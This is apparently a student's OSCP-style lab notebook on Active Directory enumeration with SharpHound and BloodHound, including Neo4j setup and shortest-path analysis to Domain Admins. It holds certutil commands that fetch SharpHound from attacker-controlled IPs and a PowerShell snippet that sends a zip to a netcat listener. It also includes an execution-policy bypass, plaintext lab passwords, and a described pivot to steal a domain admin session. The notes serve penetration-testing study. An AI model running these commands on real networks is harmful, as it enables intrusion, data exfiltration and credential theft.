## Password
```Ultranew
Ff0836506fc7f008232bd34@*21
```
``` New
XTmf]DHvtUHA%R5
```
```
KLSksdnsgbb@12
```
```
┌──(root㉿kali)-[/home/kali/Desktop/Tools]
└─# ./bloodhound-cli containers start

```
## Sharphound
```
certutil -urlcache -f http://192.168.45.223:80/Scripts/SharpHound.ps1 sharphound.ps1
```
```
certutil -urlcache -f http://10.10.14.6:80/Scripts/SharpHound.ps1 sharphound.ps1
```

```
bloodhound-python -c ALL -u support -p '#00^BlackKnight' -d blackfield.local -dc dc01.blackfield.local -ns 10.10.10.192
```

#### File Transfer
### 🔹 1. On Kali (Listen for incoming file):

```
nc -lvnp 4444 > bloodhound.zip
```


---

### 🔹 2. On Windows (PowerShell), run this:
```powershell
$client = New-Object System.Net.Sockets.TCPClient("192.168.45.186", 4444)
$stream = $client.GetStream()
$bytes = [System.IO.File]::ReadAllBytes("C:\Users\svc_mssql\desktop\access2.zip")
$stream.Write($bytes, 0, $bytes.Length)
$stream.Close()
$client.Close()

```
Copy-Item "C:\Users\stephanie\Desktop\bloodhound.zip" -Destination "\\192.168.45.172\share\"
```

- add dc to hosts and  remove ns, if dns resolution error

- and also ping check and then run
### 1. Check for Nested membership groups in graph


## Neo4j

```
MATCH (n) DETACH DELETE n;
```


## 🔎 22.4 – Active Directory: Automated Enumeration

> Combine SharpHound (data collection) + BloodHound (graph-based analysis) for rapid AD recon

---

### 🛠️ SharpHound via PowerShell (.ps1)

1. **Download latest SharpHound** from [https://github.com/BloodHoundAD/SharpHound](https://github.com/BloodHoundAD/SharpHound)
2. **Extract** `Sharphound.ps1`
3. **Transfer** it to target (e.g., CLIENT75)
4. Open PowerShell:
```powershell
powershell -ep bypass
```

```
Import-Module .\sharphound.ps1
```

✅ Module is now imported into memory

---

### 📚 Check available options

```powershell
Get-Help Invoke-BloodHound
```

- `Invoke-BloodHound` is the function used to trigger data collection
- Supports many flags like `-CollectionMethod`, `-OutputDirectory`, `-ZipFilename`, etc.

---

### 🚀 Run full data collection

```powershell
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Users\dave\Desktop\ -OutputPrefix "OSCP-ad"
```

```powershell
Invoke-BloodHound -CollectionMethod ACL,Container,GPOLocalGroup -OutputDirectory C:\Users\Dave\Desktop\ -OutputPrefix "OSCp-ad"
```
- `All` = collects everything except local GPOs
- Output: JSON files auto-zipped
- Optional: `-Stealth`, `-SearchForest`, `-RandomFilenames`, etc.

---

### 🗃️ Example Output

```powershell
ls C:\Users\stephanie\Desktop\
```

You’ll see something like:
```
corp audit_20240810201601_BloodHound.zip
MTk2MmZkNjItY2IyNC00MWMzLTk5YzMtM2E1ZDcwYThkMzRl.bin
```

📌 Notes:
- `.zip` → needed for BloodHound
- `.bin` → cache, can be deleted

---

### 🧩 Internals: What SharpHound does

- Uses APIs like `NetSessionEnum`, `NetWkstaUserEnum`, LDAP
- Collects:
  - Group memberships
  - ACLs / DACLs
  - SPNs
  - Sessions / logons
  - GPOs
  - RDP / PSRemote / DCOM / CertServices
  - User rights

---

### ⚠️ OPSEC Consideration

- SharpHound generates **a lot** of network noise
- Easy to detect with modern monitoring
- Use outside business hours, or during red-team allowed windows

---

### 🧪 Optional: Looping Collection

Use if you want dynamic collection over time:
```powershell
Invoke-BloodHound -Loop -LoopInterval "01:00:00"
```

> Example: catch a user session that didn't exist during initial snapshot.

---

### 🧠 Summary

| Step              | Command                                                                 |
|-------------------|-------------------------------------------------------------------------|
| Import            | `Import-Module .\Sharphound.ps1`                                        |
| Run collection    | `Invoke-BloodHound -CollectionMethod All -OutputDirectory ...`          |
| View output       | `ls C:\Users\stephanie\Desktop\`                                         |
| Delete cache      | Remove `.bin` if not looping                                             |

Next up: **import into BloodHound GUI** to visualize attack paths.

---
## 🔍 22.4.2 – Analyzing Data using BloodHound

> Combine SharpHound + BloodHound to map & abuse AD paths visually

##### Bloodhound Community Edition

```
bh-start
```
```
┌──(root㉿kali)-[/home/kali/Desktop/Tools]
└─# echo "alias bh-start='cd /home/kali/Desktop/Tools && ./bloodhound-cli containers start'" >> ~/.zshrc
source ~/.zshrc

                                                                                                                                      
┌──(root㉿kali)-[/home/kali/Desktop/Tools]
└─# bloodhound-cli containers start

bloodhound-cli: command not found
                                                                                                                                      
┌──(root㉿kali)-[/home/kali/Desktop/Tools]
└─# bh-start

```
---

### 🔧 Step 1: Start Neo4j (Kali)

```bash
sudo neo4j start
```

- Runs on: http://localhost:7474
- First login: `neo4j` / `neo4j`
- You’ll be prompted to **change the password** (remember it!)

---

### 💻 Step 2: Start BloodHound

```bash
bloodhound
```

- Login with: `neo4j` / `your-new-password`
- Neo4j must be running before this
- BloodHound connects and opens the interface

---

### 📤 Step 3: Import Data

- Transfer SharpHound `.zip` output to Kali
- Use **Upload Data** button or **drag-drop** in BloodHound
- Wait for progress bar to complete

---

### 📊 Step 4: Explore Database Info

1. Click the ☰ Hamburger menu (top-left)
2. View:
   -  # of Users
   - Groups
   - Sessions
   - ACLs
3. Optionally: Refresh DB Stats

---

### 🧠 Step 5: Analysis Queries

Click **Analysis** → Use built-in queries:

#### 🔎 Domain Admins
```
Find all Domain Admins
```

- Visualizes all users in `Domain Admins` group
- Nodes = circles, move them freely
- Settings → Enable “Always Display” node labels for clarity

---

### 🔗 Step 6: Shortest Path Queries

#### 🚀 Shortest Paths to Domain Admins

```
Find Shortest Paths to Domain Admins
```

- Reveals possible paths to DA from **any object**
- Useful for privilege escalation chains

#### ☠️ Mark Owned Principals

Right-click your known foothold objects:
- ✅ User: `stephanie` → Mark as Owned
- ✅ Host: `CLIENT75` → Mark as Owned

They’ll display a 💀 icon.

Then run:

```
Find Shortest Paths to Domain Admins from Owned Principals
```

- Shows the **attack path** from what you control → to high value targets

---

### 📌 Example Attack Path (from this lab)

1. `CLIENT75` (you’re logged in)
2. `stephanie` has RDP to `CLIENT74`
3. `jeffadmin` has session on `CLIENT74`
4. `jeffadmin` ∈ `Domain Admins`

🎯 Goal:
- Pivot to `CLIENT74`
- Steal/impersonate `jeffadmin`
- You’re now DA

---

### 🧰 BloodHound Tips

- Right-click **edges** → `? Help` → shows abuse guidance
- Abuse tab gives attack technique, OPSEC risks, references
- Explore other queries like:
  - Users with Foreign Object Control
  - Shortest Paths to High Value Targets
  - Kerberoastable Users
  - Path to DC Sync Rights

---

### ✅ Summary

| Task | Command |
|------|---------|
| Start DB | `sudo neo4j start` |
| Launch BH | `bloodhound` |
| Import Data | Drag `.zip` into GUI |
| Mark Owned | Right-click node → "Mark as Owned" |
| Run Paths | Analysis → Shortest Path queries |

---

🧠 **Pro Tip**: In large AD environments, BloodHound can spot complex privilege escalation paths that would be very hard to find manually.

---
